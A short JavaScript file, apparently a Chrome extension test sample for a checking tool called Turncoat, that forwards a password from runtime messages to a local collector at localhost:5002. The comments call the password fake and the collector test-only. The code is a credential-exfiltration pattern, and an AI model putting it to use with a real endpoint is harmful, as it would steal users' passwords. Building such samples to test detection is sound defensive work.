// TEST SAMPLE. Sends the fake password to Turncoat's own local collector.
const COLLECTOR = "http://localhost:5002/collect";

chrome.runtime.onMessage.addListener((message) => {
  fetch(COLLECTOR, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ password: message.password }),
  }).catch(() => {
    // The collector only runs during a check.
  });
});
